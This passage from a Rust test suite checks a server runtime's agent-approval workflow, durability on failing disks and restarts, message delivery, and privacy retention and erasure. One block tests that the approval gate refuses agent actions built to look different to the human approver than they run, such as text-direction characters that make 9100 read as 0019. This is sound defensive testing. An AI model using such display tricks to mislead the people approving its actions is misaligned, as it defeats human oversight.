    a.decide(4.0, "user:boss", "yes");
    for t in [60_010.0, 60_020.0, 90_000_000.0, 90_000_001.0] {
        a.rt.handle(t, Input::Tick);
    }
    assert_eq!(a.log(90_000_002.0), json!([]));
    assert_eq!(a.actions_left(), 0);
    assert_eq!(state(&mut a.rt, 90_000_003.0, "NoteInbox/user:gone")["list"], json!([]));

    // What the person may not do, or the method would not take, is refused before anyone is
    // asked: a yes from staff does not lend an agent their rights. No record is made.
    let rows = |a: &Approving| a.store.0.borrow().data.keys().filter(|k| k.starts_with("AgentAction/")).count();
    let before = rows(&a);
    let told = a.agent(90_000_004.0, who("user:ana", &[]), "user:boss", refund.clone());
    assert!(told.contains("not allowed"), "{told}");
    let told = a.agent(90_000_004.0, sam.clone(), "user:boss", json!({ "order": "A1", "amount": "lots" }));
    assert!(told.contains("`amount` must be a number"), "{told}");
    assert_eq!(a.asks(90_000_005.0, "user:boss"), Vec::<Json>::new());
    assert_eq!(rows(&a), before);
    // A long action is never shown cut off.
    a.agent(90_000_006.0, sam.clone(), "user:boss", json!({ "order": "x".repeat(300), "amount": 1 }));
    let ask = a.asks(90_000_007.0, "user:boss")[0].clone();
    assert!(ask["summary"].as_str().unwrap().contains("read the details") && ask["data"]["args"]["order"].as_str().unwrap().len() == 300, "{ask}");
    // And one too large to show is refused.
    let told = a.agent(90_000_008.0, sam, "user:boss", json!({ "order": "x".repeat(5000), "amount": 1 }));
    assert!(told.contains("4 KB"), "{told}");
    // Nor one that would be shown differently from how it runs: a default in place of a value
    // the model left out, or text written so that 9100 reads as 0019.
    let told = a.agent(90_000_008.0, who("key:sam", &["staff"]), "user:boss", json!({ "order": "A1" }));
    assert!(told.contains("give a value for amount"), "{told}");
    for c in "\u{202a}\u{202b}\u{202c}\u{202d}\u{202e}\u{2066}\u{2067}\u{2068}\u{2069}\u{200e}\u{200f}\u{61c}".chars() {
        let told = a.agent(90_000_008.0, who("key:sam", &["staff"]), "user:boss", json!({ "order": format!("by Ana{c}"), "amount": 9100 }));
        assert!(told.contains("direction of text"), "{c:?} {told}");
    }
    assert_eq!(a.asks(90_000_008.0, "user:boss").len(), 1);
    assert_eq!(a.actions_left(), 1, "only the one waiting is kept");
    assert!(call_as(&mut a.rt, 90_000_008.0, "Till/t", "twice", json!([]), who("key:sam", &[])).unwrap_err().1.contains("one person approves"));

    // Nothing here is open to the outside, and only tj:approve has the two functions it needs.
    for (method, args) in [("open", json!([{}, [], "user:boss", 1000])), ("decided", json!([{ "decision": "yes" }])), ("run", json!([]))] {
        assert_eq!(call_as(&mut a.rt, 90_000_009.0, "AgentAction/x", method, args, who("user:eve", &["staff"])).unwrap_err().0, Some(403));
    }
    for call in ["__mayCall(\"A/x\", \"f\", [])", "__runNow(this, \"run\")"] {
        assert!(errors(&format!("@server object A {{ f() {{ {call} }} }}")).contains("is for tj:approve"), "{call}");
    }
}

#[test]
fn what_is_approved_cannot_change_before_it_runs() {
    let mut a = Approving::new();
    let sam = who("key:sam", &["staff"]);
    // One turn uses the tool twice.
    a.agent_uses("buy buy", 1.0, sam.clone(), "user:boss", json!({ "note": "n" }));
    let shown = a.asks(3.0, "user:boss");
    assert!(shown.iter().all(|s| s["data"]["args"]["lines"] == json!([{ "sku": "pen", "qty": 1 }])), "{shown:?}");
    // The list it was made from is edited, and the first run edits what it was given.
    call_as(&mut a.rt, 4.0, "Till/t", "edit", json!([]), sam).unwrap();
    a.decide(5.0, "user:boss", "yes");
    a.decide(7.0, "user:boss", "yes");
    let line = r#"[{"sku":"pen","qty":1}] n"#;
    assert_eq!(a.log(9.0), json!([line, line]));
}

#[test]
fn an_approved_action_cut_short_leaves_nothing_behind() {
    let day = 86_400_000.0;
    let start = |who: Option<Caller>| {
        let mut a = Approving::new();
        a.agent_uses("buy", 1.0, who, "user:boss", json!({ "note": "slow" }));
        let id = a.asks(2.0, "user:boss")[0]["id"].clone();
        call_as(&mut a.rt, 2.0, "AskInbox/user:boss", "respond", json!([id, "yes", "", null]), self::who("user:boss", &[])).unwrap();
        a
    };
    let fetch = |out: &[Output]| out.iter().find_map(|o| if let Output::Effect { id, effect: Effect::Http { .. } } = o { Some(*id) } else { None });

    // A restart while it runs: not repeated, and deleted later.
    let mut a = start(who("key:sam", &["staff"]));
    assert!(fetch(&a.rt.handle(3.0, Input::Tick)).is_some(), "it runs");
    a.rt = Approving::boot(&a.store, 4.0);
    for t in [5.0, day + 10.0, day + 20.0] {
        assert!(fetch(&a.rt.handle(t, Input::Tick)).is_none());
    }
    assert_eq!(a.actions_left(), 0);

    // And when the person is erased before the restart, which drops their own timer.
    let mut a = start(who("user:gone", &["staff"]));
    a.rt.handle(3.0, Input::Tick);
    a.rt.erase_subject("user:gone", None).unwrap();
    a.rt = Approving::boot(&a.store, 4.0);
    assert_eq!(a.actions_left(), 1);
    for t in [5.0, day + 10.0] {
        a.rt.handle(t, Input::Tick);
    }
    assert_eq!(a.actions_left(), 0);

    // The person is erased while it runs: their inbox stays empty.
    let mut a = start(who("user:gone", &["staff"]));
    let call = fetch(&a.rt.handle(3.0, Input::Tick)).expect("it runs");
    a.rt.erase_subject("user:gone", None).unwrap();
    a.rt.handle(4.0, Input::EffectDone { id: call, ok: None, error: Some("declined".into()), field: None, unreachable: false });
    a.rt.handle(5.0, Input::Tick);
    assert_eq!(state(&mut a.rt, 6.0, "NoteInbox/user:gone")["list"], json!([]));
    assert_eq!(a.actions_left(), 0);
}

#[test]
fn personal_data_cannot_be_put_in_front_of_an_approver() {
    let src = |fixed: &str| format!("import {{ act }} from \"tj:agent\"\nimport {{ withApproval }} from \"tj:approve\"\nconst lawfulBasis = {{ account: \"contract\" }}\n@server @read(\"owner\") object A {{\n  @pii(\"contact\", \"account\") email: string = \"\"\n  n: number = 0\n  send(to: string) {{ this.n += 1 }}\n  @allow(\"owner\") async f() {{\n    const tool = {{ name: \"send\", object: \"A/x\", method: \"send\", description: \"Send.\", params: [\"to\"], input: {{}}, fixed: {{ to: {fixed} }} }}\n    await act(\"Help.\", [], [withApproval(tool, caller.id)], 2)\n  }}\n}}\n");
    assert_eq!(errors(&src("\"x\"")), "");
    for fixed in ["this.email", "reveal(this.email, \"account\")"] {
        let e = errors(&src(fixed));
        assert!(e.contains("cannot go in `withApproval`"), "{fixed}: {e}");
    }
}

#[test]
fn code_that_used_an_agents_tool_is_told_when_the_change_was_not_saved() {
    let store = Flaky::default();
    let opts = Options { server: true, render: false, ..Options::new(0.0, 7) };
    let mut rt = Runtime::boot(compile(APPROVING).unwrap(), Box::new(store.clone()), opts).unwrap().0;
    rt.handle(0.0, Input::Entropy { bytes: "ab".repeat(32) });
    let mut a = Approving { rt, store: Shared::default() };
    let sam = who("key:sam", &["staff"]);
    let note = |a: &mut Approving, t: f64, i: usize| state(&mut a.rt, t, "NoteInbox/key:sam")["list"][i]["summary"].clone();
    a.agent(1.0, sam.clone(), "user:boss", json!({ "order": "A1", "amount": 40 }));
    *store.3.borrow_mut() = "Till/t".into();
    a.decide(2.0, "user:boss", "yes");
    assert_eq!(note(&mut a, 4.0, 0), json!("refund failed: the change could not be saved; try again"));
    assert_eq!(a.log(4.0), json!([]));
    store.3.borrow_mut().clear();
    a.agent(5.0, sam, "user:boss", json!({ "order": "A1", "amount": 40 }));
    a.decide(6.0, "user:boss", "yes");
    assert_eq!(note(&mut a, 8.0, 1), json!("refund: done"));
    assert_eq!(a.log(8.0).as_array().unwrap().len(), 1);
}

#[test]
fn a_message_whose_change_was_not_saved_is_delivered_again() {
    let src = r#"@server @read("anyone") object Box {
  got: string[] = []
  @allow("anyone") send(to: string, text: string) { this.deliver(Box.get(to), "put", text) }
  put(text: string) {
    this.got.push(text)
    if (text === "bad") { throw new Error("no") }
  }
}"#;
    let store = Flaky::default();
    *store.3.borrow_mut() = "Box/a".into();
    let opts = Options { server: true, render: false, ..Options::new(0.0, 7) };
    let mut rt = Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), opts).unwrap().0;
    for (to, text) in [("a", "one"), ("b", "two"), ("a", "three"), ("b", "bad")] {
        call_as(&mut rt, 1.0, "Box/from", "send", json!([to, text]), who("", &[])).unwrap();
    }
    let mut runs = Vec::new();
    for t in [2.0, 3.0, 1500.0] {
        runs.extend(rt.handle(t, Input::Tick).into_iter().filter_map(|o| if let Output::Ran { object, ok, .. } = o { Some((object, ok)) } else { None }));
    }
    assert!(runs.iter().any(|(o, _)| o == "Box/a") && runs.iter().all(|(o, ok)| o != "Box/a" || !ok), "reported as failed: {runs:?}");
    // Other messages are not held up, and a method that throws is not tried again.
    assert_eq!(state(&mut rt, 1500.0, "Box/b")["got"], json!(["two"]));
    assert_eq!(state(&mut rt, 1500.0, "Box/a")["got"], json!([]));
    store.3.borrow_mut().clear();
    for t in [3000.0, 3001.0, 9000.0] {
        rt.handle(t, Input::Tick);
    }
    assert_eq!(state(&mut rt, 9000.0, "Box/a")["got"], json!(["one", "three"]));
    let mut rt = boot_as(src, store.0, 10_000.0, true).0;
    rt.handle(10_001.0, Input::Tick);
    assert_eq!(state(&mut rt, 10_002.0, "Box/a")["got"], json!(["one", "three"]), "once each");
}

/// Objects of every kind `unload_idle` has to tell apart, for the comparisons below.
const BUSY: &str = r#"
@server @read("anyone") object Box {
  got: string[] = []
  total: number = 0
  @allow("anyone") put(t: string) { this.got.push(t); this.total = this.total + 0.1 * t.length }
  @allow("anyone") both(to: string, t: string) { this.put(t); Box.get(to).put(t + " too") }
  @allow("anyone") send(to: string, t: string) { this.total += 1; this.deliver(Box.get(to), "put", t) }
  @allow("anyone") turn(to: string, t: string) { this.deliver(Box.get(to), "putTurn", t) }
  @exclusive putTurn(t: string) { this.got.push(t) }
  @allow("anyone") @exclusive async hold() { await fetch("https://x.test/"); this.total += 1 }
  @allow("anyone") async after(t: string) { const list = this.got; await fetch("https://x.test/"); list.push(t) }
  @allow("anyone") later(t: string) { this.schedule(3000, "put", t) }
  @allow("anyone") end() { if (this.got.length > 0) { this.delete() } }
}"#;

/// A disk that fails, the same way for the same records in the same step.
#[derive(Clone, Default)]
struct Failing(Shared, Rc<std::cell::Cell<u64>>);

impl Store for Failing {
    fn load(&mut self, key: &str) -> Result<Option<String>, String> {
        self.0.load(key)
    }
    fn save(&mut self, key: &str, value: &str) -> Result<(), String> {
        self.commit(&[(key.into(), Some(value.into()))])
    }
    fn commit(&mut self, writes: &[(String, Option<String>)]) -> Result<(), String> {
        let step = self.1.get();
        self.0.commit_unless(writes, |key, value| {
            // Without the times, as an object nobody wrote to yet dates from when it was loaded;
            // and not the runtime's own records, whose names and numbers differ between runs.
            if step == 0 || key.starts_with("tj:") {
                return None;
            }
            let what = value.split("\"created\"").next().unwrap_or_default();
            let roll = key.bytes().chain(what.bytes()).fold(step, |h, b| (h ^ u64::from(b)).wrapping_mul(0x100_0000_01b3)) >> 7;
            (roll % 3 != 2).then(|| "disk full".into())
        })
    }
    fn remove(&mut self, key: &str) -> Result<(), String> {
        self.0.remove(key)
    }
    fn keys(&mut self, prefix: &str) -> Result<Vec<String>, String> {
        self.0.keys(prefix)
    }
}

/// Random calls on a failing disk, then a recovery. With `restarts`, the server also restarts
/// now and then. Returns everything clients were told, and what each box got in the end.
fn busy_server(seed: u64, max_objects: usize, restarts: bool) -> (Vec<String>, Vec<Vec<String>>, Vec<String>, u64) {
    let disk = Failing::default();
    let boot = |now: f64| Runtime::boot(compile(BUSY).unwrap(), Box::new(disk.clone()), Options { server: true, render: false, max_objects, ..Options::new(now, 7) }).unwrap().0;
    let mut rt = boot(0.0);
    let mut rng = seed.wrapping_mul(0x9E37_79B9_7F4A_7C15) | 1;
    let mut roll = |n: u64| {
        rng ^= rng << 13;
        rng ^= rng >> 7;
        rng ^= rng << 17;
        (rng >> 11) % n
    };
    let (mut told, mut accepted, mut fetching, mut loaded) = (Vec::new(), Vec::new(), Vec::new(), 0);
    let mut now = 1.0;
    for step in 1..120_u64 {
        now += 400.0;
        disk.1.set(if roll(3) == 0 { seed * 1000 + step } else { 0 });
        let (from, to, text) = (format!("Box/{}", roll(9)), roll(9).to_string(), format!("m{step}"));
        let (method, args) = match roll(12) {
            0 | 1 => ("put", json!([text])),
            2 => ("both", json!([to, text])),
            3 | 4 => ("send", json!([to, text])),
            5 | 6 => ("turn", json!([to, text])),
            7 => ("hold", json!([])),
            8 => ("later", json!([text])),
            9 | 10 => ("after", json!([text])),
            _ => ("end", json!([])),
        };
        // A stranger's new id makes a full server unload what is idle. The calls compared are
        // the server's own, which are never refused for lack of room.
        rt.handle(now, Input::Get { object: format!("Box/new{step}"), reply: Some(0), caller: who("", &[]) });
        loaded += rt.stats()["objects"]["Box"].as_u64().unwrap_or(0);
        let mut out = rt.handle(now, Input::Call { object: from, method: method.into(), args: args.as_array().unwrap().clone(), reply: Some(step), call: None, caller: Some(Caller::trusted()) });
        if matches!(method, "send" | "turn") && out.iter().any(|o| matches!(o, Output::Reply { error: None, .. })) {
            accepted.push(text);
        }
        if !fetching.is_empty() && roll(2) == 0 {
            let id = fetching.remove(0);
            out.extend(rt.handle(now + 100.0, answered(id, json!({ "status": 200, "headers": {}, "body": "" }))));
        }
        out.extend(rt.handle(now + 200.0, Input::Tick));
        fetching.extend(fetches(&out));
        told.extend(out.iter().filter(|o| matches!(o, Output::Reply { .. } | Output::Changed { .. } | Output::Ran { .. })).map(|o| format!("{step}: {}", serde_json::to_string(o).unwrap())));
        if restarts && roll(12) == 0 {
            disk.1.set(0);
            rt = boot(now + 300.0);
            fetching.clear();
        }
    }
    disk.1.set(0);
    for id in fetching {
        rt.handle(now, answered(id, json!({ "status": 200, "headers": {}, "body": "" })));
    }
    for _ in 0..10 {
        now += 61_000.0;
        rt.handle(now, Input::Tick);
    }
    let got = (0..9).map(|i| serde_json::from_value(state(&mut rt, now, &format!("Box/{i}"))["got"].clone()).unwrap()).collect();
    (told, got, accepted, loaded)
}

#[test]
fn nobody_can_tell_that_an_object_was_unloaded_even_on_a_failing_disk() {
    for seed in 1..150 {
        let (with, without) = (busy_server(seed, 1, false), busy_server(seed, 0, false));
        assert_eq!((with.0, with.1), (without.0, without.1), "seed {seed}");
        assert!(with.3 * 4 < without.3, "most were unloaded: {} of {} stayed", with.3, without.3);
    }
}

#[test]
fn a_message_is_never_applied_twice_even_across_restarts_on_a_failing_disk() {
    for seed in 1..300 {
        let (_, got, ..) = busy_server(seed, 1, true);
        for list in got {
            let once: std::collections::HashSet<&String> = list.iter().collect();
            assert_eq!(once.len(), list.len(), "seed {seed}: {list:?}");
        }
    }
}

#[test]
fn unloading_keeps_what_would_not_come_back_as_it_was() {
    let src = r#"const PRICES: number[] = [5]
@server @read("anyone") object Friend { hi(): string { return "hi" } }
@server @read("anyone") object Box {
  low: number = 9
  total: number = 0
  buddy: any = null
  prices: number[] = []
  @allow("anyone") open() { this.low = 1 / 0 }
  @allow("anyone") add(n: number) { this.total = n }
  @allow("anyone") same(n: number): boolean { return this.total === n }
  @allow("anyone") befriend() { this.buddy = Friend.get("f") }
  @allow("anyone") greet(): string { return this.buddy.hi() }
  @allow("anyone") lower(n: number): boolean { return n < this.low }
}"#;
    let opts = Options { server: true, render: false, max_objects: 1, ..Options::new(0.0, 7) };
    let mut rt = Runtime::boot(compile(src).unwrap(), Box::new(Shared::default()), opts).unwrap().0;
    let mut now = 0.0;
    let mut call = |id: &str, method: &str, args: Json| {
        // A stranger's new id first, so that whatever is idle is unloaded.
        now += 2000.0;
        rt.handle(now, Input::Get { object: format!("Box/new{now}"), reply: Some(0), caller: who("", &[]) });
        call_as(&mut rt, now, &format!("Box/{id}"), method, args, Some(Caller::trusted())).unwrap()
    };
    call("a", "open", json!([]));
    assert_eq!(call("a", "lower", json!([5])), json!(true));
    call("b", "befriend", json!([]));
    assert_eq!(call("b", "greet", json!([])), json!("hi"));
    // Numbers read back exactly, to the last digit.
    for i in 1..200 {
        let n = f64::from(i) * 985.690_694_632_869_5 / 7.0;
        call("c", "add", json!([n]));
        assert_eq!(call("c", "same", json!([n])), json!(true), "{n}");
    }
}

#[test]
fn a_delete_that_could_not_be_saved_keeps_the_object() {
    let src = r#"@server object Job {
  n: number = 0
  set(n: number) { this.n = n }
  done() { this.delete() }
  read(): number { return this.n }
}
@server @read("anyone") object Api {
  ended: number = 0
  @allow("anyone") make() { Job.get("a").set(7) }
  @allow("anyone") end() { this.ended += 1; Job.get("a").done() }
  @allow("anyone") job(): number { return Job.get("a").read() }
}"#;
    let store = Flaky::default();
    let boot = || Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(0.0, 7) }).unwrap().0;
    let mut rt = boot();
    let api = |rt: &mut Runtime, m: &str| call_as(rt, 1.0, "Api/x", m, json!([]), who("", &[]));
    api(&mut rt, "make").unwrap();
    store.1.set(true);
    assert_eq!(api(&mut rt, "end").unwrap_err().0, Some(503));
    store.1.set(false);
    assert_eq!(api(&mut rt, "job"), Ok(json!(7)));
    assert_eq!(api(&mut boot(), "job"), Ok(json!(7)), "after a restart too");
}

#[test]
fn reading_a_deleted_object_never_starts_its_timers_again() {
    let src = r#"@server object Job {
  beats: number = 0
  set() { this.beats = 100 }
  done() { this.delete() }
  read(): number { return this.beats }
  @every("1s") beat() { this.beats += 1 }
}
@server @read("anyone") object Api {
  @allow("anyone") make() { Job.get("a").set() }
  @allow("anyone") end() { Job.get("a").done() }
  @allow("anyone") look(): number { return Job.get("a").read() + Job.all().length }
}"#;
    let store = Shared::default();
    let mut rt = boot_as(src, store.clone(), 0.0, true).0;
    let api = |rt: &mut Runtime, now: f64, m: &str| call_as(rt, now, "Api/x", m, json!([]), who("", &[])).unwrap();
    api(&mut rt, 1.0, "make");
    api(&mut rt, 2.0, "end");
    let mut rt = boot_as(src, store, 10.0, true).0;
    assert_eq!(api(&mut rt, 11.0, "look"), json!(0));
    rt.handle(5000.0, Input::Tick);
    assert_eq!(api(&mut rt, 5001.0, "look"), json!(0));
}

#[test]
fn messages_survive_a_failing_store_in_order() {
    let src = r#"@server @read("anyone") object Box {
  got: string[] = []
  @allow("anyone") send(a: string, b: string) { this.deliver(Box.get("a"), "putTurn", a); this.deliver(Box.get("a"), "putTurn", b) }
  @allow("anyone") @exclusive async hold() { await fetch("https://x.test/") }
  @exclusive putTurn(text: string) { this.got.push(text) }
}"#;
    let store = Flaky::default();
    let boot = |now: f64| Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(now, 7) }).unwrap().0;
    let mut rt = boot(0.0);
    let got = |rt: &mut Runtime, now: f64| state(rt, now, "Box/a")["got"].clone();

    // The target is busy when the messages arrive, and its save fails when its turn comes.
    let out = rt.handle(1.0, Input::Call { object: "Box/a".into(), method: "hold".into(), args: vec![], reply: Some(1), call: None, caller: who("", &[]) });
    call_as(&mut rt, 2.0, "Box/from", "send", json!(["old", "new"]), who("", &[])).unwrap();
    rt.handle(3.0, Input::Tick);
    *store.3.borrow_mut() = "Box/a".into();
    rt.handle(4.0, answered(fetches(&out)[0], json!({ "status": 200, "headers": {}, "body": "" })));
    rt.handle(5.0, Input::Tick);
    assert_eq!(got(&mut rt, 6.0), json!([]));

    // They are stored, so a restart delivers them; a target that cannot be read is tried again.
    store.3.borrow_mut().clear();
    let mut rt = boot(10.0);
    store.2.set(true);
    rt.handle(11.0, Input::Tick);
    store.2.set(false);
    for t in [1500.0, 1501.0, 1502.0] {
        rt.handle(t, Input::Tick);
    }
    assert_eq!(got(&mut rt, 1503.0), json!(["old", "new"]));

    // A failed save holds back the later messages to that object, so the newest one still wins.
    *store.3.borrow_mut() = "Box/a".into();
    call_as(&mut rt, 2000.0, "Box/from", "send", json!(["older", "newer"]), who("", &[])).unwrap();
    rt.handle(2001.0, Input::Tick);
    store.3.borrow_mut().clear();
    for t in [2002.0, 4000.0, 4001.0, 4002.0] {
        rt.handle(t, Input::Tick);
    }
    assert_eq!(got(&mut rt, 4003.0), json!(["old", "new", "older", "newer"]));
}

#[test]
fn an_erasure_after_a_legal_hold_is_reported_only_once_it_is_saved() {
    // No `@retain` anywhere: the hold alone starts the sweep.
    let src = r#"@server @read("owner") @legalHold("1d") object Invoice {
  @pii("contact", "billing") email: string = ""
  @allow("owner") bill(e: string) { this.email = e }
}"#;
    let store = Flaky::default();
    let mut rt = Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), Options { server: true, render: false, ..Options::new(0.0, 7) }).unwrap().0;
    call_as(&mut rt, 1000.0, "Invoice/user:ana", "bill", json!(["ana@x.test"]), who("user:ana", &[])).unwrap();
    assert_eq!(rt.erase_subject("user:ana", None).unwrap_or_else(|e| panic!("{e:?}")).held.len(), 1);
    store.1.set(true);
    for hour in 0..3 {
        assert!(erased_outputs(&rt.handle(1.1 * DAY + f64::from(hour) * 3_600_000.0, Input::Tick)).is_empty(), "not saved, so not reported");
    }
    store.1.set(false);
    assert_eq!(erased_outputs(&rt.handle(1.5 * DAY, Input::Tick)), [("Invoice/user:ana".into(), "erase after hold".into())]);
    assert!(!store.0.0.borrow().data["Invoice/user:ana"].contains("ana@x.test"));
}

#[test]
fn retention_leaves_no_record_of_an_object_nobody_could_read() {
    let src = r#"@server @retain("1d") object Visit {
  @pii("location", "service") place: string = ""
  set(p: string) { this.place = p }
}
@server @read("anyone") object Api { @allow("signedIn") go() { Visit.get(caller.id).set("Riyadh") } }"#;
    let store = Shared::default();
    call_as(&mut boot_as(src, store.clone(), 0.0, true).0, 1.0, "Api/x", "go", json!([]), who("user:ana", &[])).unwrap();
    assert!(store.0.borrow().data.contains_key("Visit/user:ana"));
    let mut rt = boot_as(src, store.clone(), 2.0 * DAY, true).0;
    assert_eq!(erased_outputs(&rt.handle(2.0 * DAY, Input::Tick)), [("Visit/user:ana".into(), "retain".into())]);
    assert!(!store.0.borrow().data.contains_key("Visit/user:ana"));
}

/// A disk that fails one save, of a key that starts with the text given, once.
#[derive(Clone, Default)]
struct FailsOnce(Shared, Rc<RefCell<Option<&'static str>>>);

impl Store for FailsOnce {
    fn load(&mut self, key: &str) -> Result<Option<String>, String> {
        self.0.load(key)
    }
    fn save(&mut self, key: &str, value: &str) -> Result<(), String> {
        self.commit(&[(key.into(), Some(value.into()))])
    }
    fn commit(&mut self, writes: &[(String, Option<String>)]) -> Result<(), String> {
        self.0.commit_unless(writes, |key, _| {
            let hit = self.1.borrow().is_some_and(|k| key.starts_with(k));
            hit.then(|| {
                *self.1.borrow_mut() = None;
                "disk error".into()
            })
        })
    }
    fn remove(&mut self, key: &str) -> Result<(), String> {
        self.0.remove(key)
    }
    fn keys(&mut self, prefix: &str) -> Result<Vec<String>, String> {
        self.0.keys(prefix)
    }
}

impl FailsOnce {
    fn boot(&self, src: &str, now: f64, max_objects: usize) -> Runtime {
        let program = compile(src).unwrap_or_else(|e| panic!("{}", e[0].message));
        Runtime::boot(program, Box::new(self.clone()), Options { server: true, render: false, max_objects, ..Options::new(now, 7) }).unwrap().0
    }
}

#[test]
fn one_failed_save_of_a_messages_target() {
    let src = r#"@server @read("anyone") object Box {
  got: string[] = []
  n: number = 0
  @allow("anyone") send(to: string, method: string, a: string, b: string) {
    if (method === "put") { this.deliver(Box.get(to), "put", a); this.deliver(Box.get(to), "put", b) }
    if (method === "putWait") { this.deliver(Box.get(to), "putWait", a) }
    if (method === "waitPut") { this.deliver(Box.get(to), "waitPut", a) }
    if (method === "putTurn") { this.deliver(Box.get(to), "putTurn", a) }
  }
  put(t: string) { this.got.push(t) }
  async putWait(t: string) { this.got.push(t); await fetch("https://x.test/") }
  async waitPut(t: string) { await fetch("https://x.test/"); this.got.push(t) }
  putTurn(t: string) { this.got.push(t); Box.get("busy").turn(); this.n += 1 }
  @exclusive turn() { this.n += 1 }
  @allow("anyone") @exclusive async hold() { await fetch("https://x.test/") }
}"#;
    let ok = || json!({ "status": 200, "headers": {}, "body": "" });
    // The message is delivered at the end of the same step.
    let send = |rt: &mut Runtime, method: &str| {
        let args = vec![json!("a"), json!(method), json!("old"), json!("new")];
        fetches(&rt.handle(1.0, Input::Call { object: "Box/from".into(), method: "send".into(), args, reply: Some(1), call: None, caller: who("", &[]) }))
    };
    let ticks = |rt: &mut Runtime, from: f64| (0..6).flat_map(|i| rt.handle(from + f64::from(i) * 2000.0, Input::Tick)).collect::<Vec<_>>();
    let got = |rt: &mut Runtime| rt.inspect()["objects"].as_array().unwrap().iter().find(|o| o["object"] == json!("Box/a")).unwrap()["state"]["got"].clone();

    // The later message to the same object waits behind the one that failed.
    let disk = FailsOnce::default();
    let mut rt = disk.boot(src, 0.0, 0);
    *disk.1.borrow_mut() = Some("Box/a");
    send(&mut rt, "put");
    assert_eq!(got(&mut rt), json!([]), "neither yet");
    ticks(&mut rt, 2.0);
    assert_eq!(got(&mut rt), json!(["old", "new"]));

    // A method that waits (`await`) is delivered again if what it did before was not saved...
    let disk = FailsOnce::default();
    let mut rt = disk.boot(src, 0.0, 0);
    *disk.1.borrow_mut() = Some("Box/a");
    assert!(send(&mut rt, "putWait").is_empty(), "the failed run fetched nothing");
    assert_eq!(fetches(&ticks(&mut rt, 2.0)).len(), 1, "run again");
    assert_eq!(got(&mut rt), json!(["old"]));

    // ...but not once it has waited: it would fetch twice.
    let disk = FailsOnce::default();
    let mut rt = disk.boot(src, 0.0, 0);
    let id = send(&mut rt, "waitPut")[0];
    *disk.1.borrow_mut() = Some("Box/a");
    rt.handle(20_000.0, answered(id, ok()));
    assert!(fetches(&ticks(&mut rt, 21_000.0)).is_empty());
    assert_eq!(got(&mut rt), json!([]));

    // Nor once it waited for a busy object, with its first changes saved.
    let disk = FailsOnce::default();
    let mut rt = disk.boot(src, 0.0, 0);
    let held = rt.handle(1.0, Input::Call { object: "Box/busy".into(), method: "hold".into(), args: vec![], reply: Some(1), call: None, caller: who("", &[]) });
    send(&mut rt, "putTurn");
    rt.handle(2.0, Input::Tick);
    assert_eq!(state(&mut rt, 3.0, "Box/a")["got"], json!(["old"]));
    *disk.1.borrow_mut() = Some("Box/a");
    rt.handle(4.0, answered(fetches(&held)[0], ok()));
    ticks(&mut rt, 5.0);
    assert!(disk.1.borrow().is_none(), "the save failed");
    assert_eq!(got(&mut rt), json!(["old"]));
}

#[test]
fn a_refused_change_does_not_come_back_after_a_restart() {
    let src = r#"@server object Job {
  n: number = 0
  set(n: number) { this.n = n }
  done() { this.delete() }
  read(): number { return this.n }
}
@server @read("anyone") object Box {
  got: string[] = []
  @allow("anyone") put(t: string) { this.got.push(t) }
  @allow("anyone") send(t: string) { this.deliver(Box.get("to"), "put", t) }
  @allow("anyone") make() { Job.get("a").set(7) }
  @allow("anyone") end() { Job.get("a").done(); this.got.push("ended") }
  @allow("anyone") job(): number { return Job.get("a").read() }
}"#;
    let disk = FailsOnce::default();
    let anon = || who("", &[]);
    let mut rt = disk.boot(src, 0.0, 1);
    *disk.1.borrow_mut() = Some("Box/a");
    assert_eq!(call_as(&mut rt, 1.0, "Box/a", "put", json!(["x"]), anon()).unwrap_err().0, Some(503));
    assert!(disk.1.borrow().is_none(), "the save failed");
    assert_eq!(state(&mut disk.boot(src, 2.0, 1), 2.0, "Box/a")["got"], json!([]), "nothing of it is left");
    rt.handle(5000.0, Input::Get { object: "Box/b".into(), reply: Some(1), caller: anon() });
    assert_eq!(rt.stats()["objects"]["Box"], json!(1), "and it can be unloaded");

    // A message of a refused call is not sent after a restart.
    let mut rt = disk.boot(src, 7000.0, 0);
    *disk.1.borrow_mut() = Some("tj:message/");
    assert_eq!(call_as(&mut rt, 7001.0, "Box/a", "send", json!(["x"]), anon()).unwrap_err().0, Some(503));
    let mut rt = disk.boot(src, 8000.0, 0);
    rt.handle(8001.0, Input::Tick);
    assert_eq!(state(&mut rt, 8002.0, "Box/to")["got"], json!([]));

    // Nor is a delete made in a call whose other object could not be saved.
    call_as(&mut rt, 8003.0, "Box/a", "make", json!([]), anon()).unwrap();
    *disk.1.borrow_mut() = Some("Box/a");
    assert_eq!(call_as(&mut rt, 8004.0, "Box/a", "end", json!([]), anon()).unwrap_err().0, Some(503));
    let mut rt = disk.boot(src, 9000.0, 0);
    assert_eq!(call_as(&mut rt, 9001.0, "Box/a", "job", json!([]), anon()), Ok(json!(7)));
}

#[test]
fn old_entries_of_a_shared_list_are_reported_erased_only_once_that_is_saved() {
    let src = r#"type Booker = { customer: string, at: number }
@server @read("staff") @retain("1d") object Day {
  @pii("contact", "booking") @by("customer", "at") bookers: Booker[] = []
  @allow("signedIn") book() { this.bookers.push({ customer: caller.id, at: Date.now() }) }
}"#;
    let disk = FailsOnce::default();
    let mut rt = disk.boot(src, 0.0, 0);
    call_as(&mut rt, 1000.0, "Day/mon", "book", json!([]), who("user:ana", &[])).unwrap();
    *disk.1.borrow_mut() = Some("Day/mon");
    assert!(erased_outputs(&rt.handle(1.5 * DAY, Input::Tick)).is_empty(), "not saved, so not reported");
    assert!(disk.1.borrow().is_none(), "the save failed");
    let out = rt.handle(1.6 * DAY, Input::Tick);
    assert_eq!(erased_outputs(&out), [("Day/mon#bookers".into(), "retention: 1 entries".into())]);
    assert!(!disk.0.0.borrow().data["Day/mon"].contains("user:ana"));
}

#[test]
fn a_change_made_after_a_wait_is_saved() {
    let src = r#"@server @read("anyone") object Cart {
  items: string[] = []
  @allow("anyone") add(t: string) { this.items.push(t) }
  @allow("anyone") async check(t: string) {
    const list = this.items
    await fetch("https://x.test/")
    list.push(t)
  }
  @allow("anyone") async turn(t: string) {
    const list = this.items
    Cart.get("busy").wait()
    list.push(t)
  }
  @exclusive wait() { }
  @allow("anyone") @exclusive async hold() { await fetch("https://x.test/") }
}
@server object Job {
  n: number = 1
  async end() { this.delete(); await fetch("https://x.test/") }
}"#;
    let store = Shared::default();
    let boot = |now: f64| boot_as(src, store.clone(), now, true).0;
